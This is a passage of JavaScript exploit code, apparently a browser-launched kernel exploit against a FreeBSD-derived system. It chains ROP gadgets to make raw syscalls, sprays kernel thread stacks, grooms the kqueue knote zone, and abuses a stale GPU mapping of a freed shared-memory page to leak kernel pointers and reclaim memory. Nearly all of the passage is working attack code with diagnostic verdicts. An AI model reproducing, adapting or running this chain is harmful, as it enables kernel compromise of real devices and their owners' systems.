    kstk_setup_thread(kstk_stack_base + 100 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(100);
    kstk_setup_thread(kstk_stack_base + 101 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(101);
    kstk_setup_thread(kstk_stack_base + 102 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(102);
    kstk_setup_thread(kstk_stack_base + 103 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(103);
    kstk_setup_thread(kstk_stack_base + 104 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(104);
    kstk_setup_thread(kstk_stack_base + 105 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(105);
    kstk_setup_thread(kstk_stack_base + 106 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(106);
    kstk_setup_thread(kstk_stack_base + 107 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(107);
    kstk_setup_thread(kstk_stack_base + 108 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(108);
    kstk_setup_thread(kstk_stack_base + 109 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(109);
    kstk_setup_thread(kstk_stack_base + 110 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(110);
    kstk_setup_thread(kstk_stack_base + 111 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(111);

    // Wave 6 -> wait -> rebuild -> wave 7 (112..127)
    p12_setup_wait();
    probePreWait('kstk-wave7');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave7', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 112 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(112);
    kstk_setup_thread(kstk_stack_base + 113 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(113);
    kstk_setup_thread(kstk_stack_base + 114 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(114);
    kstk_setup_thread(kstk_stack_base + 115 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(115);
    kstk_setup_thread(kstk_stack_base + 116 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(116);
    kstk_setup_thread(kstk_stack_base + 117 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(117);
    kstk_setup_thread(kstk_stack_base + 118 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(118);
    kstk_setup_thread(kstk_stack_base + 119 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(119);
    kstk_setup_thread(kstk_stack_base + 120 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(120);
    kstk_setup_thread(kstk_stack_base + 121 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(121);
    kstk_setup_thread(kstk_stack_base + 122 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(122);
    kstk_setup_thread(kstk_stack_base + 123 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(123);
    kstk_setup_thread(kstk_stack_base + 124 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(124);
    kstk_setup_thread(kstk_stack_base + 125 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(125);
    kstk_setup_thread(kstk_stack_base + 126 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(126);
    kstk_setup_thread(kstk_stack_base + 127 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(127);

    // Wave 7 -> wait -> rebuild -> free -> immediate post-free wave (128..143)
    p12_setup_wait();
    probePreWait('kstk-wave8');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave8', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    // Open one kqueue fd and pre-drain the KNOTE UMA zone with 8 batches
    // of 128 EVFILT_USER registrations (1024 live knotes).
    p12_frame(362, 0, 0, 0, 0, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kq-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kqFdL = stage_view.getUint32(RESULT_OFF, true);
    const kqFdH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kq-open', `res=0x${hex32(kqFdH)}${hex32(kqFdL)}`);
    if (kqFdH !== 0 || kqFdL >= 0x80000000) { verdict('KQ_OPEN_FAIL|res=0x' + hex32(kqFdH) + hex32(kqFdL), 'fail'); return; }
    const evkq_fd = kqFdL;

    // Child threads are already parked and will not touch their old chain
    // pages; reuse the free stage region after the GPU page for a 512-entry
    // kevent changelist (512 * 32 = 0x4000 bytes).
    const KQ_CH_OFF = p12_map_off + 0x4000;
    if (KQ_CH_OFF + 0x4000 > 0x20000) { verdict('KQ_CH_SPACE_FAIL', 'fail'); return; }
    const writeKevents = (baseIdent, count) => {
      for (let i = 0; i < count; i++) {
        const o = KQ_CH_OFF + i * 32;
        stage_write64(stage_view, o + 0x00, baseIdent + i);
        stage_view.setUint16(o + 0x08, 0xfff5, true); // EVFILT_USER (-11)
        stage_view.setUint16(o + 0x0a, 0x0001, true); // EV_ADD
        stage_view.setUint32(o + 0x0c, 0, true);
        stage_write64(stage_view, o + 0x10, 0);
        stage_write64(stage_view, o + 0x18, 0);
      }
    };
    let kqRvL = 0, kqRvH = 0;
    writeKevents(0x10000, 512);
    p12_frame(363, evkq_fd, stage.backing + KQ_CH_OFF, 512, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kq-pre0'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kqRvL = stage_view.getUint32(RESULT_OFF, true); kqRvH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kq-pre0', `rv=0x${hex32(kqRvH)}${hex32(kqRvL)}`);
    if (kqRvL !== 0 || kqRvH !== 0) { verdict('KQ_PRE_FAIL|kq-pre0|rv=0x' + hex32(kqRvH) + hex32(kqRvL), 'fail'); return; }

    writeKevents(0x20000, 512);
    p12_frame(363, evkq_fd, stage.backing + KQ_CH_OFF, 512, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kq-pre1'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kqRvL = stage_view.getUint32(RESULT_OFF, true); kqRvH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kq-pre1', `rv=0x${hex32(kqRvH)}${hex32(kqRvL)}`);
    if (kqRvL !== 0 || kqRvH !== 0) { verdict('KQ_PRE_FAIL|kq-pre1|rv=0x' + hex32(kqRvH) + hex32(kqRvL), 'fail'); return; }

    writeKevents(0x30000, 512);
    p12_frame(363, evkq_fd, stage.backing + KQ_CH_OFF, 512, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kq-pre2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kqRvL = stage_view.getUint32(RESULT_OFF, true); kqRvH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kq-pre2', `rv=0x${hex32(kqRvH)}${hex32(kqRvL)}`);
    if (kqRvL !== 0 || kqRvH !== 0) { verdict('KQ_PRE_FAIL|kq-pre2|rv=0x' + hex32(kqRvH) + hex32(kqRvL), 'fail'); return; }

    writeKevents(0x40000, 512);
    p12_frame(363, evkq_fd, stage.backing + KQ_CH_OFF, 512, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kq-pre3'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kqRvL = stage_view.getUint32(RESULT_OFF, true); kqRvH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kq-pre3', `rv=0x${hex32(kqRvH)}${hex32(kqRvL)}`);
    if (kqRvL !== 0 || kqRvH !== 0) { verdict('KQ_PRE_FAIL|kq-pre3|rv=0x' + hex32(kqRvH) + hex32(kqRvL), 'fail'); return; }

    // Prepare 512 post-free EVFILT_USER changes that will force fresh
    // KNOTE slab pages after the victim is freed.
    const KQ_POST_IDENT = 0x100000;
    writeKevents(KQ_POST_IDENT, 512);

    const BATCH_OFF = p12_map_off + 0x2200;
    if (BATCH_OFF + 0x1e00 > 0x20000) { verdict('KSTK_BATCH_SPACE_FAIL', 'fail'); return; }
    const BATCH_RES_OFF = BATCH_OFF + 0x400;
    const BATCH_CHAIN_OFF = BATCH_OFF + 0x500;
    const BATCH_UC_OFF = BATCH_OFF + 0x1000;
    const BATCH_SIG_RSP_OFF = BATCH_OFF + 0x1600;
    const BATCH_SIG_RBP_OFF = BATCH_OFF + 0x1800;

    // Build a single-trigger batch: ftruncate(fd,0) -> close(fd) ->
    // sigreturn(UC) -> kevent(kq, 128 changes) with no JS in between.
    let batchPos = BATCH_CHAIN_OFF;
    const batchPush = (v) => { stage_write64(stage_view, batchPos, v); batchPos += 8; };
    batchPush(targets.pop_rax); batchPush(480);
    batchPush(targets.pop_rdi); batchPush(p12v_fd);
    batchPush(targets.pop_rsi); batchPush(0);
    batchPush(trampoline);
    batchPush(targets.pop_rdi); batchPush(stage.backing + BATCH_RES_OFF + 0x00);
    batchPush(targets.store_rax);
    batchPush(targets.pop_rax); batchPush(6);
    batchPush(targets.pop_rdi); batchPush(p12v_fd);
    batchPush(targets.pop_rsi); batchPush(0);
    batchPush(trampoline);
    batchPush(targets.pop_rdi); batchPush(stage.backing + BATCH_RES_OFF + 0x08);
    batchPush(targets.store_rax);
    batchPush(targets.pop_rax); batchPush(417); // sigreturn
    batchPush(targets.pop_rdi); batchPush(stage.backing + BATCH_UC_OFF);
    batchPush(trampoline);
    if (batchPos > BATCH_OFF + 0x1e00) { verdict('KSTK_BATCH_OVERFLOW', 'fail'); return; }

    for (let i = 0; i < uc_backup.length; i++) stage_raw[BATCH_UC_OFF + i] = uc_backup[i];
    stage_write64(stage_view, BATCH_UC_OFF + 0x48, evkq_fd);
    stage_write64(stage_view, BATCH_UC_OFF + 0x50, stage.backing + KQ_CH_OFF);
    stage_write64(stage_view, BATCH_UC_OFF + 0x58, 512);
    stage_write64(stage_view, BATCH_UC_OFF + 0x60, 0);
    stage_write64(stage_view, BATCH_UC_OFF + 0x68, 0);
    stage_write64(stage_view, BATCH_UC_OFF + 0x70, 0);
    stage_write64(stage_view, BATCH_UC_OFF + 0x78, 363);
    stage_write64(stage_view, BATCH_UC_OFF + 0x88, stage.backing + BATCH_SIG_RBP_OFF);
    stage_write64(stage_view, BATCH_UC_OFF + 0x90, 0);
    stage_write64(stage_view, BATCH_UC_OFF + 0xE0, trampoline);
    stage_write64(stage_view, BATCH_UC_OFF + 0xF8, stage.backing + BATCH_SIG_RSP_OFF);
    stage_write64(stage_view, BATCH_UC_OFF + 0x110, 0x10000);
    for (let i = 0; i < 16; i++) stage_write64(stage_view, BATCH_SIG_RSP_OFF + i * 8, targets.ret);
    writeStackTail(BATCH_SIG_RSP_OFF + 0x80, RESULT_OFF);
    writeSigTail(BATCH_SIG_RBP_OFF, RESULT_OFF);

    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + BATCH_CHAIN_OFF);
    pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);
    stage_write64(stage_view, STAGE_K, targets.ap);
    stage_write64(stage_view, STAGE_K + 8, stage.backing + JMPBUF_ROP);
    stage_write64(stage_view, STAGE_K + 16, targets.longjmp_fn);
    skipPackOnce = true;
    phaseQuiet = true;
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    phaseQuiet = false;

    const brLo = (o) => stage_view.getUint32(o, true);
    const brHi = (o) => stage_view.getUint32(o + 4, true);
    const bFtL = brLo(BATCH_RES_OFF + 0x00), bFtH = brHi(BATCH_RES_OFF + 0x00);
    const bClL = brLo(BATCH_RES_OFF + 0x08), bClH = brHi(BATCH_RES_OFF + 0x08);
    const bKvL = brLo(RESULT_OFF), bKvH = brHi(RESULT_OFF);
    probePost('kstk-batch', `ft=0x${hex32(bFtH)}${hex32(bFtL)}|cl=0x${hex32(bClH)}${hex32(bClL)}|kv=0x${hex32(bKvH)}${hex32(bKvL)}|threads=0x${hex32(kstkThreads)}`);
    if (bFtL !== 0 || bFtH !== 0) { verdict('P12V_FREE_FTRUNC_FAIL|res=0x' + hex32(bFtH) + hex32(bFtL), 'fail'); return; }
    if (bClL !== 0 || bClH !== 0) { verdict('P12V_FREE_CLOSE_FAIL|res=0x' + hex32(bClH) + hex32(bClL), 'fail'); return; }
    if (bKvL !== 0 || bKvH !== 0) { verdict('KQ_POST_FAIL|rv=0x' + hex32(bKvH) + hex32(bKvL), 'fail'); return; }
    if (kstkThreads === 0) {
      verdict('KSTK_THR_NEW_FAIL|res=0x' + hex32(kstkFailHi) + hex32(kstkFailLo), 'fail');
      return;
    }

    p12_frame(240, stage.backing + p12_ts_off, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kstk-settle');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kstkSetL = stage_view.getUint32(RESULT_OFF, true);
    const kstkSetH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-settle', `res=0x${hex32(kstkSetH)}${hex32(kstkSetL)}|threads=0x${hex32(kstkThreads)}|failLo=0x${hex32(kstkFailLo)}|failHi=0x${hex32(kstkFailHi)}`);

    let kstkPtrs = 0;
    let kstkSample = '';
    let kstkRaw = '';
    let kstkRawH = -1;
    let kstkRawL = 0;
    let kstkNZ = 0;
    const kstk_scan = () => {
      for (let off = 0; off < 0x1000; off += 8) {
        const hi = stage_view.getUint32(p12_dst_off + off + 4, true);
        const lo = stage_view.getUint32(p12_dst_off + off, true);
        if (hi !== 0 || lo !== 0) {
          kstkNZ++;
          if (!kstkRaw) { kstkRaw = `0x${hex32(hi)}${hex32(lo)}`; kstkRawH = hi; kstkRawL = lo; }
        }
        if (hi >= 0xffff8000) {
          kstkPtrs++;
          if (kstkPtrs <= 6) kstkSample += (kstkSample ? ',' : '') + `0x${hex32(hi)}${hex32(lo)}`;
        }
      }
    };

    stage_write64(stage_view, p12_dst_off, 0xDEADBEEFCAFEBABEn);
    p12_setup_gpu_copy(p12v_va, 0x1000);
    probePreWait('kstk-gpu-read');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kr0L = stage_view.getUint32(RESULT_OFF, true);
    const kr0H = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-gpu-read', `chunk=0|io=0x${hex32(kr0H)}${hex32(kr0L)}`);
    if (kr0L !== 0 || kr0H !== 0) { verdict('KSTK_GPU_READ_FAIL|chunk=0|io=0x' + hex32(kr0H) + hex32(kr0L), 'fail'); return; }
    p12_setup_wait();
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_scan();

    stage_write64(stage_view, p12_dst_off, 0xDEADBEEFCAFEBABEn);
    p12_setup_gpu_copy(p12v_va + 0x1000, 0x1000);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kr1L = stage_view.getUint32(RESULT_OFF, true);
    const kr1H = stage_view.getUint32(RESULT_OFF + 4, true);
    if (kr1L !== 0 || kr1H !== 0) { verdict('KSTK_GPU_READ_FAIL|chunk=1|io=0x' + hex32(kr1H) + hex32(kr1L), 'fail'); return; }
    p12_setup_wait();
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_scan();

    stage_write64(stage_view, p12_dst_off, 0xDEADBEEFCAFEBABEn);
    p12_setup_gpu_copy(p12v_va + 0x2000, 0x1000);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kr2L = stage_view.getUint32(RESULT_OFF, true);
    const kr2H = stage_view.getUint32(RESULT_OFF + 4, true);
    if (kr2L !== 0 || kr2H !== 0) { verdict('KSTK_GPU_READ_FAIL|chunk=2|io=0x' + hex32(kr2H) + hex32(kr2L), 'fail'); return; }
    p12_setup_wait();
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_scan();

    stage_write64(stage_view, p12_dst_off, 0xDEADBEEFCAFEBABEn);
    p12_setup_gpu_copy(p12v_va + 0x3000, 0x1000);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kr3L = stage_view.getUint32(RESULT_OFF, true);
    const kr3H = stage_view.getUint32(RESULT_OFF + 4, true);
    if (kr3L !== 0 || kr3H !== 0) { verdict('KSTK_GPU_READ_FAIL|chunk=3|io=0x' + hex32(kr3H) + hex32(kr3L), 'fail'); return; }
    p12_setup_wait();
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_scan();
    if (kstkPtrs >= 3) {
      verdict('P12_KSTACK_OK|threads=0x' + hex32(kstkThreads) + '|ptrs=0x' + hex32(kstkPtrs) + '|sample=' + kstkSample, 'pass');
      return;
    }
    verdict('P12_KSTACK_MISMATCH|threads=0x' + hex32(kstkThreads) + '|ptrs=0x' + hex32(kstkPtrs) + '|nz=0x' + hex32(kstkNZ) + '|raw=' + (kstkRaw || 'zero') + '|sample=' + kstkSample, 'fail');
    return;

    // Reclaim the freed page with physhm and write a marker in userland.
    p12_frame(629, 1, 2, 0, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-physhm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vPfdL = stage_view.getUint32(RESULT_OFF, true);
    const p12vPfdH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-physhm-open', `res=0x${hex32(p12vPfdH)}${hex32(p12vPfdL)}`);
    if (p12vPfdH !== 0 || p12vPfdL >= 0x80000000) {
      verdict('P12V_PHYSHM_OPEN_FAIL|res=0x' + hex32(p12vPfdH) + hex32(p12vPfdL), 'fail');
      return;
    }
    const p12v_pfd = p12vPfdL;

    p12_frame(480, p12v_pfd, 0x4000, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-physhm-ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('p12v-physhm-ftruncate', `res=0x${hex32(stage_view.getUint32(RESULT_OFF + 4, true))}${hex32(stage_view.getUint32(RESULT_OFF, true))}`);

    // One aligned free page directly after the single GPU page.
    const p12_reclaim_off = p12_map_off + 0x4000;
    const p12_reclaim_addr = stage.backing + p12_reclaim_off;
    if ((p12_reclaim_addr % 0x4000) !== 0 || p12_reclaim_off + 0x4000 > 0x20000) {
      verdict('P12V_RECLAIM_ALIGN_FAIL', 'fail');
      return;
    }
    p12_frame(477, p12_reclaim_addr, 0x4000, 0x33, 0x11, p12v_pfd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-physhm-map');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vPmL = stage_view.getUint32(RESULT_OFF, true);
    const p12vPmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-physhm-map', `res=0x${hex32(p12vPmH)}${hex32(p12vPmL)}|want=0x${hex64(p12_reclaim_addr)}|off=0x${hex32(p12_reclaim_off)}`);
    if (p12vPmH !== Math.floor(p12_reclaim_addr / 4294967296) || p12vPmL !== (p12_reclaim_addr % 4294967296)) {
      verdict('P12V_PHYSHM_MAP_FAIL|res=0x' + hex32(p12vPmH) + hex32(p12vPmL), 'fail');
      return;
    }
    for (let mo = 0; mo < 0x4000; mo += 0x1000) {
      stage_view.setUint32(p12_reclaim_off + mo, 0xA1B2C3D4, true);
      stage_view.setUint32(p12_reclaim_off + mo + 4, 0x55667788, true);
    }

    // Read the stale GPU mapping again into DST.
    p12_write_copy_cmd(p12v_va, p12_dst_va, 8);
    p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-gpu-stale-read');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('p12v-gpu-stale-read', `io=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}`);
    p12_frame(240, stage.backing + p12_ts_off, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-gpu-stale-wait');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('p12v-gpu-stale-wait', `res=0x${hex32(stage_view.getUint32(RESULT_OFF + 4, true))}${hex32(stage_view.getUint32(RESULT_OFF, true))}`);

    const p12Stale0 = stage_view.getUint32(p12_dst_off, true);
    const p12Stale1 = stage_view.getUint32(p12_dst_off + 4, true);
    if (p12Stale0 === 0xA1B2C3D4 && p12Stale1 === 0x55667788) {
      probePost('p12-stale-ok', `p=0x${hex64(p12v_va)}|reclaim=0x${hex64(p12_reclaim_addr)}|data=0x${hex32(p12Stale1)}${hex32(p12Stale0)}`);
    } else {
      probePost('p12-stale-mismatch', `got=0x${hex32(p12Stale1)}${hex32(p12Stale0)}|p=0x${hex64(p12v_va)}|reclaim=0x${hex64(p12_reclaim_addr)}`);
    }

    // [10] Fresh victim + thr_new kernel-stack spray + full 16 KiB GPU read.
    const p12SleepEntry = targets.lkEntries.find((e) => e.slot === 0x3598);
    const p12SleepFn = p12SleepEntry ? p12SleepEntry.value : 0;
    if (!p12SleepFn) {
      verdict('P12_THR_SLEEP_MISSING', 'fail');
      return;
    }
    beacon('P12_SLEEP', `fn=0x${hex64(p12SleepFn)}`);
    const P12_THR_N = 64;
    const P12_THR_STACK = 0x8000;
    const P12_THR_STACK_TOTAL = P12_THR_N * P12_THR_STACK;
    const P12_THR_PARAM_OFF = 0x12000;

    // Fresh victim shm (separate from GPU command shm).
    p12_frame(482, 1, 0x202, 0x1ff);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-shm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12v2shL = stage_view.getUint32(RESULT_OFF, true);
    const p12v2shH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-shm-open', `res=0x${hex32(p12v2shH)}${hex32(p12v2shL)}`);
    if (p12v2shH !== 0 || p12v2shL >= 0x80000000) {
      verdict('P12V2_SHM_OPEN_FAIL', 'fail');
      return;
    }
    const p12v2_fd = p12v2shL;

    p12_frame(480, p12v2_fd, 0x4000, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12v2trL = stage_view.getUint32(RESULT_OFF, true);
    const p12v2trH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-ftruncate', `res=0x${hex32(p12v2trH)}${hex32(p12v2trL)}|fd=0x${hex32(p12v2_fd)}`);
    if (p12v2trH !== 0 || p12v2trL !== 0) {
      verdict('P12V2_FTRUNCATE_FAIL', 'fail');
      return;
    }

    p12_frame(477, 0, 0x4000, 0x11, 0x2, p12v2_fd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12v2mmL = stage_view.getUint32(RESULT_OFF, true);
    const p12v2mmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-mmap', `res=0x${hex32(p12v2mmH)}${hex32(p12v2mmL)}`);
    if (p12v2mmH === 0xffffffff && p12v2mmL === 0xffffffff) {
      verdict('P12V2_MMAP_FAIL', 'fail');
      return;
    }
    const p12v2_va = p12v2mmL + p12v2mmH * 4294967296;

    // Warm the GPU PTEs immediately after mmap, before allocating the 2 MiB
    // anon stack region. Use the 8-byte copy already proven by the stale test
    // and probe each 4 KiB offset separately; this gives per-slot progress if
    // a page faults.
    for (let w = 0; w < 4; w++) {
      p12_write_copy_cmd(p12v2_va + w * 0x1000, p12_dst_va, 8);
      p12_frame(54, p12GcL, 0xC0108102, stage.backing + p12_sub_off, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      probePreWait('p12v2-gpu-warm');
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const wL = stage_view.getUint32(RESULT_OFF, true);
      const wH = stage_view.getUint32(RESULT_OFF + 4, true);
      probePost('p12v2-gpu-warm', `w=0x${hex32(w)}|io=0x${hex32(wH)}${hex32(wL)}|p=0x${hex64(p12v2_va + w * 0x1000)}`);
      if (wL !== 0 || wH !== 0) {
        verdict('P12V2_GPU_WARM_FAIL|w=0x' + hex32(w) + '|io=0x' + hex32(wH) + hex32(wL), 'fail');
        return;
      }
      p12_frame(240, stage.backing + p12_ts_off, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    }

    // Allocate the user-stack region before freeing victim2 so that only
    // thr_new allocations race for the freed pages.
    p12_frame(477, 0, P12_THR_STACK_TOTAL, 3, 0x1002, -1n, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-stack-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12stkL = stage_view.getUint32(RESULT_OFF, true);
    const p12stkH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-stack-mmap', `res=0x${hex32(p12stkH)}${hex32(p12stkL)}|len=0x${hex32(P12_THR_STACK_TOTAL)}`);
    if (p12stkH === 0xffffffff && p12stkL === 0xffffffff) {
      verdict('P12_THR_STACK_MMAP_FAIL', 'fail');
      return;
    }
    const p12_stack_base = p12stkL + p12stkH * 4294967296;

    p12_frame(203, p12v2_va, 0x4000, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-mlock');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12v2mlL = stage_view.getUint32(RESULT_OFF, true);
    const p12v2mlH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-mlock', `res=0x${hex32(p12v2mlH)}${hex32(p12v2mlL)}`);
    if (p12v2mlL !== 0 || p12v2mlH !== 0) {
      verdict('P12V2_MLOCK_FAIL', 'fail');
      return;
    }

    p12_frame(74, p12v2_va, 0x4000, 0x13);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-mprotect-cow');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12v2mpL = stage_view.getUint32(RESULT_OFF, true);
    const p12v2mpH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-mprotect-cow', `res=0x${hex32(p12v2mpH)}${hex32(p12v2mpL)}`);
    if (p12v2mpL !== 0 || p12v2mpH !== 0) {
      verdict('P12V2_MPROTECT_FAIL', 'fail');
      return;
    }

    p12_frame(480, p12v2_fd, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-ftruncate0');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
